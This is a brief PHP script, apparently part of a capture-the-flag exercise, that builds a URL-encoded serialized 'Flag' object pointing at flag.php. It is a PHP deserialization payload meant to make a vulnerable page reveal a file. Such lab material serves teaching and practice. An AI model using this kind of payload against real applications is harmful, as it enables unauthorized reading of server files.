<?php 
class Flag{  //flag.php  
    public $file;  
}

$a = new Flag();
$a->file = "flag.php";
echo urlencode(serialize($a));
?>